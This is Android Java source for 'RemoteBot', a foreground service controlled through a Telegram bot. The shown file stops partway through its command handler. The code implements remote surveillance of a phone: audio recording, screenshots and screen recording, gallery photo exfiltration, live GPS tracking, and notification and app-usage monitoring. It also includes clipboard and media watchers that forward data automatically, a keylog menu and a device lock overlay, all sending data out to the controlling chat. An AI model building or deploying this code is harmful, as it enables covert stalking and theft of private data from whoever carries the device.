package com.example.remotebot;

import android.app.*;
import android.app.admin.DevicePolicyManager;
import android.content.*;
import android.content.pm.*;
import android.database.Cursor;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.hardware.Camera;
import android.location.*;
import android.media.AudioManager;
import android.net.Uri;
import android.os.*;
import android.provider.MediaStore;
import android.provider.Settings;
import android.telephony.SmsManager;
import android.content.ClipboardManager;
import android.content.ClipData;
import android.provider.ContactsContract;

import androidx.core.app.NotificationCompat;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.*;
import java.text.SimpleDateFormat;
import java.util.*;
import java.util.concurrent.*;

/**
 * RemoteBot মূল ফোরগ্রাউন্ড সার্ভিস।
 */
public class BotService extends Service {

    public static final String EXTRA_TOKEN = "token";
    public static final String EXTRA_CHAT = "chat";
    private static final int NOTIF_ID = 1001;
    private static final String CHANNEL_ID = "bot_channel";
    private static final String PREF = "bot_prefs";

    // ReplyKeyboard prefixes
    private static final String PREFIX_FOLDER = "📁 ";
    private static final String PREFIX_PIC    = "🖼️ ";

    // ReplyKeyboard buttons
    private static final String BTN_FILES    = "📁 Files";
    private static final String BTN_MEDIA    = "📷 Media";
    private static final String BTN_DEVICE   = "📱 Device";
    private static final String BTN_MESSAGES = "💬 Messages";
    private static final String BTN_CONTROL  = "🎯 Control";
    private static final String BTN_SYSTEM   = "⚙️ System";
    private static final String BTN_KEYLOG   = "🔑 Keylog";
    private static final String BTN_INFO     = "ℹ️ Info";
    private static final String BTN_BACK     = "🔙 Back";
    private static final String BTN_CLOSE    = "❌ Close";

    private TelegramApi api;
    private String token;
    private long authorizedChat;
    private volatile boolean running = true;
    private MediaWatcher watcher;
    private ClipboardWatcher clipWatcher;
    private Scheduler scheduler;
    private AppUsageMonitor usageMonitor;
    private Thread liveLocThread;
    private volatile boolean liveLocRunning = false;
    private final ExecutorService workers = Executors.newFixedThreadPool(4);

    // ==================== LIFECYCLE ====================

    @Override
    public void onCreate() {
        super.onCreate();
        createNotificationChannel();
        scheduler = new Scheduler();
        PinManager.migrateIfNeeded(this);
        FlashlightManager.init(this);
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (intent != null) {
            token = intent.getStringExtra(EXTRA_TOKEN);
            authorizedChat = intent.getLongExtra(EXTRA_CHAT, 0);
            getSharedPreferences(PREF, MODE_PRIVATE).edit()
                    .putString("token", token)
                    .putLong("chat", authorizedChat)
                    .apply();
        } else {
            token = getSharedPreferences(PREF, MODE_PRIVATE).getString("token", null);
            authorizedChat = getSharedPreferences(PREF, MODE_PRIVATE).getLong("chat", 0);
        }
        if (token == null || token.isEmpty()) { stopSelf(); return START_NOT_STICKY; }

        api = new TelegramApi(token);

        // Android 14+ FGS type বাধ্যতামূলক
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            startForeground(NOTIF_ID, buildNotification(),
                    ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC);
        } else {
            startForeground(NOTIF_ID, buildNotification());
        }

        watcher = new MediaWatcher(this, api, authorizedChat);
        watcher.start();
        clipWatcher = new ClipboardWatcher(this, api, authorizedChat);
        clipWatcher.start();

        new Thread(this::pollLoop, "telegram-poll").start();
        return START_STICKY;
    }

    @Override
    public void onDestroy() {
        running = false;
        workers.shutdownNow();
        if (scheduler != null) scheduler.shutdown();
        if (usageMonitor != null) usageMonitor.stop();
        if (watcher != null) watcher.stop();
        if (clipWatcher != null) clipWatcher.stop();
        liveLocRunning = false;
        if (liveLocThread != null) liveLocThread.interrupt();
        FlashlightManager.release();
        super.onDestroy();
    }

    @Override
    public IBinder onBind(Intent intent) { return null; }

    // ==================== POLLING ====================

    private void pollLoop() {
        long offset = 0;
        int backoff = 1000;
        while (running) {
            try {
                JSONArray updates = api.getUpdates(offset, 25);
                backoff = 1000;
                if (updates != null) {
                    for (int i = 0; i < updates.length(); i++) {
                        JSONObject u = updates.getJSONObject(i);
                        long updateId = u.getLong("update_id");
                        if (updateId >= offset) offset = updateId + 1;
                        handleUpdate(u);
                    }
                }
            } catch (Exception e) {
                try { Thread.sleep(backoff); } catch (InterruptedException ignored) {}
                backoff = Math.min(backoff * 2, 30000);
            }
        }
    }

    private void handleUpdate(JSONObject update) {
        try {
            // ---- callback_query (Inline Keyboard) ----
            if (update.has("callback_query")) {
                JSONObject cb = update.getJSONObject("callback_query");
                String cbId = cb.getString("id");
                JSONObject message = cb.optJSONObject("message");
                if (message == null) {
                    api.answerCallbackQuery(cbId, null);
                    return;
                }
                long chatId = message.getJSONObject("chat").getLong("id");
                int messageId = message.optInt("message_id", 0);
                String data = cb.optString("data", "");

                if (!isAuthorized(chatId)) {
                    api.answerCallbackQuery(cbId, "Access denied.");
                    return;
                }
                api.answerCallbackQuery(cbId, null);
                workers.submit(() -> handleCallback(chatId, messageId, data));
                return;
            }

            // ---- 일반 message ----
            JSONObject msg = update.optJSONObject("message");
            if (msg == null) return;
            long chatId = msg.getJSONObject("chat").getLong("id");
            if (!isAuthorized(chatId)) return;

            if (msg.has("document")) {
                JSONObject doc = msg.getJSONObject("document");
                String fileId = doc.getString("file_id");
                String caption = msg.optString("caption", "");
                workers.submit(() -> handleIncomingFile(chatId, fileId, caption));
                return;
            }
            if (!msg.has("text")) return;
            String text = msg.getString("text").trim();
            if (text.isEmpty()) return;
            workers.submit(() -> executeCommand(chatId, text));
        } catch (Exception ignored) {}
    }

    private boolean isAuthorized(long chatId) {
        if (chatId == authorizedChat) return true;
        String extra = getSharedPreferences(PREF, MODE_PRIVATE)
                .getString("extra_chats", "");
        if (extra.isEmpty()) return false;
        for (String s : extra.split(",")) {
            try {
                if (Long.parseLong(s.trim()) == chatId) return true;
            } catch (Exception ignored) {}
        }
        return false;
    }

    // ==================== HELPERS ====================

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel(
                    CHANNEL_ID, "RemoteBot", NotificationManager.IMPORTANCE_LOW);
            ch.setDescription("Bot service");
            NotificationManager nm = getSystemService(NotificationManager.class);
            if (nm != null) nm.createNotificationChannel(ch);
        }
    }

    private Notification buildNotification() {
        return new NotificationCompat.Builder(this, CHANNEL_ID)
                .setContentTitle("RemoteBot active")
                .setContentText("Listening for commands")
                .setSmallIcon(android.R.drawable.stat_notify_sync)
                .setOngoing(true).build();
    }

    // ==================== INLINE KEYBOARD BUILDER ====================

    private JSONObject inlineBtn(String text, String callbackData) throws Exception {
        return new JSONObject().put("text", text).put("callback_data", callbackData);
    }

    private String buildInlineKeyboard(JSONArray rows) throws Exception {
        JSONObject markup = new JSONObject();
        markup.put("inline_keyboard", rows);
        return markup.toString();
    }

    // ==================== CALLBACK HANDLER ====================

    private void handleCallback(long chatId, int messageId, String data) {
        try {
            // PIN লক সক্রিয় থাকলে শুধু unlock অনুমোদিত
            if (getSharedPreferences(PREF, MODE_PRIVATE).getBoolean("pin_lock", false)
                    && !data.startsWith("menu:main")) {
                api.editMessageText(chatId, messageId,
                        "🔒 Bot is locked. Use /unlock <pin> first.", null);
                return;
            }

            String[] parts = data.split(":", 2);
            String group = parts[0];
            String action = parts.length > 1 ? parts[1] : "";

            switch (group) {
                case "menu": handleMenuCallback(chatId, messageId, action); break;
                case "action": handleActionCallback(chatId, messageId, action); break;
                case "flash": handleFlashCallback(chatId, messageId, action); break;
                case "screen": handleScreenCallback(chatId, messageId, action); break;
                case "loc": handleLocationCallback(chatId, messageId, action); break;
                case "rec": handleRecordCallback(chatId, messageId, action); break;
                case "gal": handleGalleryCallback(chatId, messageId, action); break;
                case "lock": handleLockCallback(chatId, messageId, action); break;
                case "notif": handleNotifCallback(chatId, messageId, action); break;
                case "usage": handleUsageCallback(chatId, messageId, action); break;
                case "scrrec": handleScreenRecCallback(chatId, messageId, action); break;
                case "dev": handleDeviceCallback(chatId, messageId, action); break;
                case "security": handleSecurityCallback(chatId, messageId, action); break;
                default:
                    api.editMessageText(chatId, messageId,
                            "Unknown action: " + data, null);
            }
        } catch (Exception e) {
            api.sendMessage(chatId, "Callback error: " + e.getMessage());
        }
    }

    private void handleMenuCallback(long chatId, int messageId, String action)
            throws Exception {
        switch (action) {
            case "main":
                showMainInlineMenu(chatId, messageId);
                break;
            case "status":
                api.editMessageText(chatId, messageId,
                        buildDeviceStatusText(),
                        buildInlineKeyboard(new JSONArray()
                                .put(new JSONArray()
                                        .put(inlineBtn("🔄 Refresh", "menu:status"))
                                        .put(inlineBtn("🔙 Main", "menu:main")))));
                break;
            case "info":
                api.editMessageText(chatId, messageId,
                        deviceInfo(),
                        buildInlineKeyboard(new JSONArray()
                                .put(new JSONArray()
                                        .put(inlineBtn("🔙 Main", "menu:main")))));
                break;
            case "flash":
                api.editMessageText(chatId, messageId,
                        "🔦 <b>Flashlight Control</b>\nChoose an option:",
                        buildInlineKeyboard(new JSONArray()
                                .put(new JSONArray()
                                        .put(inlineBtn("🔦 ON", "flash:on"))
                                        .put(inlineBtn("🔦 OFF", "flash:off")))
                                .put(new JSONArray()
                                        .put(inlineBtn("📊 Status", "flash:status")))
                                .put(new JSONArray()
                                        .put(inlineBtn("🔙 Main", "menu:main")))));
                break;
            case "screen":
                api.editMessageText(chatId, messageId,
                        "🖥️ <b>Screen Control</b>",
                        buildInlineKeyboard(new JSONArray()
                                .put(new JSONArray()
                                        .put(inlineBtn("☀️ ON", "screen:on"))
                                        .put(inlineBtn("🌙 OFF", "screen:off")))
                                .put(new JSONArray()
                                        .put(inlineBtn("📊 Status", "screen:status")))
                                .put(new JSONArray()
                                        .put(inlineBtn("📸 Screenshot", "action:screenshot"))
                                        .put(inlineBtn("🎬 Recording", "scrrec:menu")))
                                .put(new JSONArray()
                                        .put(inlineBtn("🔙 Main", "menu:main")))));
                break;
            case "location":
                api.editMessageText(chatId, messageId,
                        "📍 <b>Location</b>",
                        buildInlineKeyboard(new JSONArray()
                                .put(new JSONArray()
                                        .put(inlineBtn("📍 Get Now", "loc:now")))
                                .put(new JSONArray()
                                        .put(inlineBtn("▶️ Live ON", "loc:live_on"))
                                        .put(inlineBtn("⏹️ Live OFF", "loc:live_off")))
                                .put(new JSONArray()
                                        .put(inlineBtn("📊 Status", "loc:status")))
                                .put(new JSONArray()
                                        .put(inlineBtn("🔙 Main", "menu:main")))));
                break;
            case "gallery":
                api.editMessageText(chatId, messageId,
                        "🖼️ <b>Gallery</b>",
                        buildInlineKeyboard(new JSONArray()
                                .put(new JSONArray()
                                        .put(inlineBtn("🖼️ Latest", "gal:latest"))
                                        .put(inlineBtn("📂 Folders", "gal:folders")))
                                .put(new JSONArray()
                                        .put(inlineBtn("⬅️ Prev", "gal:prev"))
                                        .put(inlineBtn("➡️ Next", "gal:next")))
                                .put(new JSONArray()
                                        .put(inlineBtn("📊 Status", "gal:status")))
                                .put(new JSONArray()
                                        .put(inlineBtn("🔙 Main", "menu:main")))));
                break;
            case "audio":
                api.editMessageText(chatId, messageId,
                        "🎙️ <b>Audio Recording</b>",
                        buildInlineKeyboard(new JSONArray()
                                .put(new JSONArray()
                                        .put(inlineBtn("10s", "rec:10"))
                                        .put(inlineBtn("30s", "rec:30"))
                                        .put(inlineBtn("60s", "rec:60")))
                                .put(new JSONArray()
                                        .put(inlineBtn("📊 Status", "rec:status"))
                                        .put(inlineBtn("⏹️ Stop", "rec:stop")))
                                .put(new JSONArray()
                                        .put(inlineBtn("🔙 Main", "menu:main")))));
                break;
            case "notif":
                api.editMessageText(chatId, messageId,
                        "🔔 <b>Notifications</b>",
                        buildInlineKeyboard(new JSONArray()
                                .put(new JSONArray()
                                        .put(inlineBtn("🔔 All ON", "notif:on"))
                                        .put(inlineBtn("🔕 All OFF", "notif:off")))
                                .put(new JSONArray()
                                        .put(inlineBtn("📊 Status", "notif:status")))
                                .put(new JSONArray()
                                        .put(inlineBtn("🔙 Main", "menu:main")))));
                break;
            case "usage":
                api.editMessageText(chatId, messageId,
                        "📱 <b>App Usage</b>",
                        buildInlineKeyboard(new JSONArray()
                                .put(new JSONArray()
                                        .put(inlineBtn("📊 Today", "usage:today"))
                                        .put(inlineBtn("📅 Week", "usage:week")))
                                .put(new JSONArray()
                                        .put(inlineBtn("🏆 Top", "usage:top"))
                                        .put(inlineBtn("📜 History", "usage:history")))
                                .put(new JSONArray()
                                        .put(inlineBtn("📊 Status", "usage:status")))
                                .put(new JSONArray()
                                        .put(inlineBtn("🔙 Main", "menu:main")))));
                break;
            case "lock":
                api.editMessageText(chatId, messageId,
                        "🔒 <b>Device Lock</b>",
                        buildInlineKeyboard(new JSONArray()
                                .put(new JSONArray()
                                        .put(inlineBtn("🔒 Activate Lock", "lock:activate")))
                                .put(new JSONArray()
                                        .put(inlineBtn("📊 Lock Status", "lock:status"))
                                        .put(inlineBtn("🔓 Overlay OFF", "lock:overlay_off")))
                                .put(new JSONArray()
                                        .put(inlineBtn("🔙 Main", "menu:main")))));
                break;
            case "security":
                api.editMessageText(chatId, messageId,
                        "🛡️ <b>Security</b>",
                        buildInlineKeyboard(new JSONArray()
                                .put(new JSONArray()
                                        .put(inlineBtn("🔐 PIN Status", "security:pinstatus")))
                                .put(new JSONArray()
                                        .put(inlineBtn("🛡️ Device Admin", "security:admin")))
                                .put(new JSONArray()
                                        .put(inlineBtn("🔙 Main", "menu:main")))));
                break;
            case "settings":
                api.editMessageText(chatId, messageId,
                        "⚙️ <b>Settings</b>\nConfigure permissions in-app.",
                        buildInlineKeyboard(new JSONArray()
                                .put(new JSONArray()
                                        .put(inlineBtn("🔙 Main", "menu:main")))));
                break;
            case "help":
                api.editMessageText(chatId, messageId,
                        helpText(),
                        buildInlineKeyboard(new JSONArray()
                                .put(new JSONArray()
                                        .put(inlineBtn("🔙 Main", "menu:main")))));
                break;
            case "screenrec":
                api.editMessageText(chatId, messageId,
                        "🎬 <b>Screen Recording</b>",
                        buildInlineKeyboard(new JSONArray()
                                .put(new JSONArray()
                                        .put(inlineBtn("10s", "scrrec:10"))
                                        .put(inlineBtn("30s", "scrrec:30")))
                                .put(new JSONArray()
                                        .put(inlineBtn("⏹️ Stop", "scrrec:stop")))
                                .put(new JSONArray()
                                        .put(inlineBtn("🔙 Main", "menu:main")))));
                break;
        }
    }

    private void showMainInlineMenu(long chatId, int messageId) throws Exception {
        JSONArray rows = new JSONArray();
        rows.put(new JSONArray()
                .put(inlineBtn("📊 DEVICE STATUS", "menu:status"))
                .put(inlineBtn("ℹ️ DEVICE INFO", "menu:info")));
        rows.put(new JSONArray()
                .put(inlineBtn("🔋 BATTERY", "action:battery"))
                .put(inlineBtn("📍 LOCATION", "menu:location")));
        rows.put(new JSONArray()
                .put(inlineBtn("🔦 FLASHLIGHT", "menu:flash"))
                .put(inlineBtn("🖥️ SCREEN CONTROL", "menu:screen")));
        rows.put(new JSONArray()
                .put(inlineBtn("📸 SCREENSHOT", "action:screenshot"))
                .put(inlineBtn("🎬 SCREEN RECORDING", "menu:screenrec")));
        rows.put(new JSONArray()
                .put(inlineBtn("🖼️ GALLERY", "menu:gallery"))
                .put(inlineBtn("🎙️ AUDIO RECORDING", "menu:audio")));
        rows.put(new JSONArray()
                .put(inlineBtn("🔔 NOTIFICATIONS", "menu:notif"))
                .put(inlineBtn("📱 APP USAGE", "menu:usage")));
        rows.put(new JSONArray()
                .put(inlineBtn("🔒 DEVICE LOCK", "menu:lock"))
                .put(inlineBtn("🛡️ SECURITY", "menu:security")));
        rows.put(new JSONArray()
                .put(inlineBtn("⚙️ SETTINGS", "menu:settings"))
                .put(inlineBtn("❓ HELP", "menu:help")));

        String kb = buildInlineKeyboard(rows);
        if (messageId != 0) {
            api.editMessageText(chatId, messageId,
                    "🖥️ <b>MAIM REMOTE CONTROL PANEL</b>\nSelect an option:", kb);
        } else {
            api.sendMessageWithKeyboard(chatId,
                    "🖥️ <b>MAIM REMOTE CONTROL PANEL</b>\nSelect an option:", kb);
        }
    }

    private String buildDeviceStatusText() {
        StringBuilder sb = new StringBuilder("📊 <b>Device Status</b>\n\n");
        sb.append(deviceInfo()).append("\n\n");
        sb.append(batteryInfo()).append("\n\n");
        sb.append("🔦 Flashlight: ").append(FlashlightManager.isOn() ? "ON" : "OFF").append("\n");
        sb.append("🎙️ Recording: ").append(AudioRecordManager.isRecording() ? "active" : "idle").append("\n");
        sb.append("📍 Live GPS: ").append(liveLocRunning ? "ON" : "OFF").append("\n");
        sb.append("🔒 Screen Lock: ").append(ScreenLockManager.isLocked(this) ? "LOCKED" : "unlocked");
        return sb.toString();
    }

    // ==================== ACTION CALLBACK (top-level buttons) ====================

    private void handleActionCallback(long chatId, int messageId, String action) {
        switch (action) {
            case "battery":
                api.editMessageText(chatId, messageId, batteryInfo(),
                        safeBackKeyboard());
                break;
            case "screenshot":
                handleScreenshotCommand(chatId);
                api.editMessageText(chatId, messageId,
                        "📸 Screenshot requested. Waiting for consent if needed...",
                        safeBackKeyboard());
                break;
            default:
                api.sendMessage(chatId, "Unknown action: " + action);
        }
    }

    private String safeBackKeyboard() {
        try {
            return buildInlineKeyboard(new JSONArray()
                    .put(new JSONArray()
                            .put(inlineBtn("🔙 Main", "menu:main"))));
        } catch (Exception e) { return null; }
    }

    // ==================== FLASH CALLBACK ====================

    private void handleFlashCallback(long chatId, int messageId, String action) {
        switch (action) {
            case "on": {
                String r = FlashlightManager.turnOn(this);
                api.editMessageText(chatId, messageId, r, safeBackKeyboard());
                break;
            }
            case "off": {
                String r = FlashlightManager.turnOff(this);
                api.editMessageText(chatId, messageId, r, safeBackKeyboard());
                break;
            }
            case "status": {
                String r = FlashlightManager.getStatus(this);
                api.editMessageText(chatId, messageId, r, safeBackKeyboard());
                break;
            }
        }
    }

    // ==================== SCREEN CALLBACK ====================

    private void handleScreenCallback(long chatId, int messageId, String action) {
        switch (action) {
            case "on":
                api.editMessageText(chatId, messageId,
                        ScreenControlHelper.screenOn(this), safeBackKeyboard());
                break;
            case "off":
                api.editMessageText(chatId, messageId,
                        ScreenControlHelper.screenOff(this), safeBackKeyboard());
                break;
            case "status":
                api.editMessageText(chatId, messageId,
                        ScreenControlHelper.screenStatus(this), safeBackKeyboard());
                break;
        }
    }

    // ==================== LOCATION CALLBACK ====================

    private void handleLocationCallback(long chatId, int messageId, String action) {
        switch (action) {
            case "now":
                workers.submit(() -> sendLocation(chatId));
                api.editMessageText(chatId, messageId,
                        "📍 Fetching location...", safeBackKeyboard());
                break;
            case "live_on":
                handleLiveLocation(chatId, "on");
                api.editMessageText(chatId, messageId,
                        "📍 Live location ON (every 10s)", safeBackKeyboard());
                break;
            case "live_off":
                handleLiveLocation(chatId, "off");
                api.editMessageText(chatId, messageId,
                        "📍 Live location OFF", safeBackKeyboard());
                break;
            case "status": {
                String s = "📍 Live: " + (liveLocRunning ? "ON" : "OFF");
                api.editMessageText(chatId, messageId, s, safeBackKeyboard());
                break;
            }
        }
    }

    // ==================== RECORD CALLBACK ====================

    private void handleRecordCallback(long chatId, int messageId, String action) {
        switch (action) {
            case "10":
            case "30":
            case "60": {
                if (AudioRecordManager.isRecording()) {
                    api.editMessageText(chatId, messageId,
                            "⚠️ Already recording.", safeBackKeyboard());
                    break;
                }
                int secs = Integer.parseInt(action);
                Intent svc = new Intent(this, AudioRecordService.class);
                svc.putExtra("seconds", secs);
                svc.putExtra("chat_id", chatId);
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(svc);
                else startService(svc);
                api.editMessageText(chatId, messageId,
                        "🎙️ Recording started (" + secs + "s max).",
                        safeBackKeyboard());
                break;
            }
            case "status": {
                String s;
                if (!AudioRecordManager.isRecording()) {
                    s = "⏹️ Not recording.";
                } else {
                    s = "🎙️ Recording\nElapsed: " + AudioRecordManager.getElapsedSeconds()
                            + "s\nRemaining: " + AudioRecordManager.getRemainingSeconds() + "s";
                }
                api.editMessageText(chatId, messageId, s, safeBackKeyboard());
                break;
            }
            case "stop": {
                if (!AudioRecordManager.isRecording()) {
                    api.editMessageText(chatId, messageId, "⏹️ Not recording.",
                            safeBackKeyboard());
                    break;
                }
                Intent stopSvc = new Intent(this, AudioRecordService.class);
                stopSvc.setAction(AudioRecordService.ACTION_STOP);
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(stopSvc);
                else startService(stopSvc);
                api.editMessageText(chatId, messageId, "🛑 Stopping...",
                        safeBackKeyboard());
                break;
            }
        }
    }

    // ==================== SCREEN RECORD CALLBACK ====================

    private void handleScreenRecCallback(long chatId, int messageId, String action) {
        switch (action) {
            case "10":
            case "30": {
                int secs = Integer.parseInt(action);
                requestScreenRecord(chatId, secs);
                api.editMessageText(chatId, messageId,
                        "🎬 Screen recording requested (" + secs + "s). "
                                + "Approve consent dialog.", safeBackKeyboard());
                break;
            }
            case "stop": {
                Intent i = new Intent(this, ScreenRecorderService.class);
                i.setAction("STOP");
                try { startService(i); } catch (Exception ignored) {}
                api.editMessageText(chatId, messageId,
                        "🛑 Screen recording stop requested.", safeBackKeyboard());
                break;
            }
        }
    }

    // ==================== GALLERY CALLBACK ====================

    private void handleGalleryCallback(long chatId, int messageId, String action) {
        switch (action) {
            case "latest":
                workers.submit(() -> sendGallery(chatId, 5));
                api.editMessageText(chatId, messageId,
                        "🖼️ Sending latest photos...", safeBackKeyboard());
                break;
            case "folders":
                api.editMessageText(chatId, messageId,
                        "🖼️ Opening gallery browser...", safeBackKeyboard());
                showGalleryRoots(chatId);
                break;
            case "prev":
                workers.submit(() -> sendGalleryPage(chatId, -1));
                api.editMessageText(chatId, messageId,
                        "🖼️ Fetching previous page...", safeBackKeyboard());
                break;
            case "next":
                workers.submit(() -> sendGalleryPage(chatId, 1));
                api.editMessageText(chatId, messageId,
                        "🖼️ Fetching next page...", safeBackKeyboard());
                break;
            case "status": {
                int page = getSharedPreferences(PREF, MODE_PRIVATE).getInt("gallery_page", 0);
                api.editMessageText(chatId, messageId,
                        "🖼️ Gallery page: " + page, safeBackKeyboard());
                break;
            }
        }
    }

    // ==================== LOCK CALLBACK ====================

    private void handleLockCallback(long chatId, int messageId, String action) {
        switch (action) {
            case "activate":
                startOverlayLock(chatId);
                api.editMessageText(chatId, messageId,
                        "🔒 Lock overlay requested.", safeBackKeyboard());
                break;
            case "overlay_off":
                stopOverlayLock(chatId);
                api.editMessageText(chatId, messageId,
                        "🔓 Overlay lock removed.", safeBackKeyboard());
                break;
            case "status": {
                StringBuilder s = new StringBuilder("🔒 Lock Status\n");
                s.append("Overlay lock: ")
                        .append(getSharedPreferences(PREF, MODE_PRIVATE)
                                .getBoolean("lock_overlay", false) ? "ON" : "OFF")
                        .append("\n");
                s.append("Screen lock: ")
                        .append(ScreenLockManager.isLocked(this) ? "ACTIVE" : "inactive")
                        .append("\n");
                long rem = ScreenLockManager.getLockoutRemaining(this);
                if (rem > 0) s.append("Lockout remaining: ").append(rem / 1000).append("s");
                api.editMessageText(chatId, messageId, s.toString(), safeBackKeyboard());
                break;
            }
        }
    }

    // ==================== NOTIFICATION CALLBACK ====================

    private void handleNotifCallback(long chatId, int messageId, String action) {
        switch (action) {
            case "on":
                getSharedPreferences(PREF, MODE_PRIVATE).edit()
                        .putBoolean("notif_enabled", true).apply();
                api.editMessageText(chatId, messageId,
                        "🔔 Notifications monitoring ON. "
                                + "Ensure Notification Access is granted.",
                        safeBackKeyboard());
                break;
            case "off":
                getSharedPreferences(PREF, MODE_PRIVATE).edit()
                        .putBoolean("notif_enabled", false).apply();
                api.editMessageText(chatId, messageId,
                        "🔕 Notifications monitoring OFF.", safeBackKeyboard());
                break;
            case "status": {
                boolean on = getSharedPreferences(PREF, MODE_PRIVATE)
                        .getBoolean("notif_enabled", true);
                String s = "🔔 Notifications: " + (on ? "ON" : "OFF")
                        + "\nAccess: " + (isNotificationAccessGranted() ? "granted" : "not granted");
                api.editMessageText(chatId, messageId, s, safeBackKeyboard());
                break;
            }
        }
    }

    private boolean isNotificationAccessGranted() {
        String flat = Settings.Secure.getString(getContentResolver(),
                "enabled_notification_listeners");
        return flat != null && flat.contains(getPackageName());
    }

    // ==================== USAGE CALLBACK ====================

    private void handleUsageCallback(long chatId, int messageId, String action) {
        switch (action) {
            case "today":
                workers.submit(() -> api.sendMessage(chatId, AppUsageReporter.todayReport(this)));
                api.editMessageText(chatId, messageId,
                        "📊 Generating today's usage...", safeBackKeyboard());
                break;
            case "week":
                workers.submit(() -> api.sendMessage(chatId, AppUsageReporter.weekReport(this)));
                api.editMessageText(chatId, messageId,
                        "📅 Generating weekly usage...", safeBackKeyboard());
                break;
            case "top":
                workers.submit(() -> api.sendMessage(chatId, AppUsageReporter.topApps(this, 5)));
                api.editMessageText(chatId, messageId,
                        "🏆 Finding top apps...", safeBackKeyboard());
                break;
            case "history":
                workers.submit(() -> api.sendMessage(chatId, AppUsageReporter.history(this)));
                api.editMessageText(chatId, messageId,
                        "📜 Fetching history...", safeBackKeyboard());
                break;
            case "status":
                api.editMessageText(chatId, messageId,
                        AppUsageReporter.status(this), safeBackKeyboard());
                break;
        }
    }

    // ==================== DEVICE CALLBACK ====================

    private void handleDeviceCallback(long chatId, int messageId, String action) {
        switch (action) {
            case "status":
                api.editMessageText(chatId, messageId,
                        buildDeviceStatusText(), safeBackKeyboard());
                break;
        }
    }

    // ==================== SECURITY CALLBACK ====================

    private void handleSecurityCallback(long chatId, int messageId, String action) {
        switch (action) {
            case "pinstatus": {
                boolean pinSet = PinManager.hasPin(this);
                boolean pinLock = getSharedPreferences(PREF, MODE_PRIVATE)
                        .getBoolean("pin_lock", false);
                String s = "🔐 PIN Status\n"
                        + "PIN set: " + (pinSet ? "yes" : "no") + "\n"
                        + "Bot lock: " + (pinLock ? "ON" : "OFF") + "\n"
                        + "Note: PIN can only be set locally in app.";
                api.editMessageText(chatId, messageId, s, safeBackKeyboard());
                break;
            }
            case "admin": {
                boolean active = DeviceAdminHelper.isAdminActive(this);
                String s = "🛡️ Device Admin: " + (active ? "active" : "not active");
                api.editMessageText(chatId, messageId, s, safeBackKeyboard());
                break;
            }
        }
    }

    // ==================== COMMAND DISPATCH ====================

    private void executeCommand(long chatId, String text) {
        try {
            // ReplyKeyboard fallback (পুরনো মেনু)
            if (handleMenuButton(chatId, text)) return;

            String[] parts = text.split("\\s+", 2);
            String cmd = parts[0].toLowerCase(Locale.ROOT);
            String arg = parts.length > 1 ? parts[1] : "";

            // PIN লক চেক
            if (getSharedPreferences(PREF, MODE_PRIVATE).getBoolean("pin_lock", false)) {
                if (cmd.equals("/unlock")) {
                    if (PinManager.verify(this, arg)) {
                        getSharedPreferences(PREF, MODE_PRIVATE)
                                .edit().putBoolean("pin_lock", false).apply();
                        api.sendMessage(chatId, "🔓 Bot unlocked.");
                    } else {
                        api.sendMessage(chatId, "❌ Wrong PIN.");
                    }
                    return;
                }
                api.sendMessage(chatId, "🔒 Bot is locked. Use /unlock <pin>");
                return;
            }

            switch (cmd) {
                // ---- General ----
                case "/start":
                case "/help":
                    try { showMainInlineMenu(chatId, 0); }
                    catch (Exception e) { api.sendMessage(chatId, "Menu error: " + e.getMessage()); }
                    api.sendMessage(chatId, helpText());
                    break;
                case "/menu":
                    try { showMainInlineMenu(chatId, 0); }
                    catch (Exception e) { api.sendMessage(chatId, "Menu error: " + e.getMessage()); }
                    break;
                case "/status":
                    api.sendMessage(chatId, buildDeviceStatusText());
                    break;
                case "/info":
                    api.sendMessage(chatId, deviceInfo());
                    break;
                case "/battery":
                    api.sendMessage(chatId, batteryInfo());
                    break;
                case "/ping":
                    api.sendMessage(chatId, "pong " + System.currentTimeMillis());
                    break;

                // ---- Flashlight ----
                case "/flash_on":
                    api.sendMessage(chatId, FlashlightManager.turnOn(this));
                    break;
                case "/flash_off":
                    api.sendMessage(chatId, FlashlightManager.turnOff(this));
                    break;
                case "/flash_status":
                    api.sendMessage(chatId, FlashlightManager.getStatus(this));
                    break;

                // ---- Screen Control ----
                case "/screen_on":
                    api.sendMessage(chatId, ScreenControlHelper.screenOn(this));
                    break;
                case "/screen_off":
                    api.sendMessage(chatId, ScreenControlHelper.screenOff(this));
                    break;
                case "/screen_status":
                    api.sendMessage(chatId, ScreenControlHelper.screenStatus(this));
                    break;
                case "/screenshot":
                    handleScreenshotCommand(chatId);
                    break;
                case "/screenshot_status":
                    api.sendMessage(chatId,
                            "🖼️ Screen capture session: "
                            + (ScreenCaptureManager.hasActiveSession() ? "active" :
                              (ScreenCaptureManager.hasConsent() ? "consent present" : "none"))
                            + "\nUse /screenshot to capture.");
                    break;
                case "/screenshot_help":
                    api.sendMessage(chatId,
                            "📸 Screenshot Help\n"
                            + "1. Send /screenshot\n"
                            + "2. If consent dialog appears, tap Allow\n"
                            + "3. Send /screenshot again — screenshot will be captured\n"
                            + "Note: Secure Window (DRM content) may appear black.");
                    break;

                // ---- Screen Recording ----
                case "/screenrec": {
                    int secs = 10;
                    try { secs = Integer.parseInt(arg.trim()); } catch (Exception ignored) {}
                    requestScreenRecord(chatId, secs);
                    break;
                }
                case "/screenrec_status":
                    api.sendMessage(chatId, "🎬 Screen recording status: "
                            + (isScreenRecording() ? "active" : "idle"));
                    break;
                case "/screenrec_stop":
                    try {
                        Intent i = new Intent(this, ScreenRecorderService.class);
                        i.setAction("STOP");
                        startService(i);
                        api.sendMessage(chatId, "🛑 Screen recording stop requested.");
                    } catch (Exception e) {
                        api.sendMessage(chatId, "❌ Stop error: " + e.getMessage());
                    }
                    break;

                // ---- Gallery ----
                case "/gallery":
                    showGalleryRoots(chatId);
                    break;
                case "/gallerylatest":
                    workers.submit(() -> sendGallery(chatId, 5));
                    break;
                case "/gallery_next":
                    workers.submit(() -> sendGalleryPage(chatId, 1));
                    break;
                case "/gallery_prev":
                    workers.submit(() -> sendGalleryPage(chatId, -1));
                    break;
